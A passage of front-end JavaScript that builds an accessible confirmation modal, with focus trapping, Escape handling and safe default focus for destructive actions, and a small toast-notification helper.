    const m = h('div', 'modal'); m.style.width = 'min(460px, 92vw)';
    m.setAttribute('role', 'dialog'); m.setAttribute('aria-modal', 'true');
    m.innerHTML = `<div class="modal-head"><h2>${esc(title)}</h2><button type="button" class="icon-btn modal-close" title="Close">${icon('x', 'xs')}</button></div><div class="modal-body" style="padding-top:14px;color:var(--text-2);white-space:pre-line">${esc(text)}</div>`;
    const f = h('div', 'modal-foot'); const no = h('button', 'btn', 'Cancel'); const yes = h('button', 'btn primary', okLabel);
    f.append(no, yes); m.appendChild(f); o.appendChild(m); document.body.appendChild(o);
    const release = trapFocus(m);
    const done = (r) => { document.removeEventListener('keydown', onEsc, true); release(); o.remove(); res(r); };
    const onEsc = (e) => { if (e.key === 'Escape') { e.preventDefault(); e.stopPropagation(); done(false); } };
    document.addEventListener('keydown', onEsc, true);
    no.onclick = () => done(false); $('.modal-close', m).onclick = () => done(false);
    yes.onclick = () => done(true); o.onclick = (e) => { if (e.target === o) done(false); };
    if (/delete|discard|revert|remove|clear|reset/i.test(String(okLabel || ''))) no.focus();
    else yes.focus();
  });
}
let toastTimer;
function toast(msg) {
  let t = $('#toast');
  if (!t) { t = h('div', 'toast'); t.id = 'toast'; t.setAttribute('role', 'status'); t.setAttribute('aria-live', 'polite'); document.body.appendChild(t); }
  t.textContent = msg; t.hidden = false;
  clearTimeout(toastTimer); toastTimer = setTimeout(() => (t.hidden = true), 2600);
}
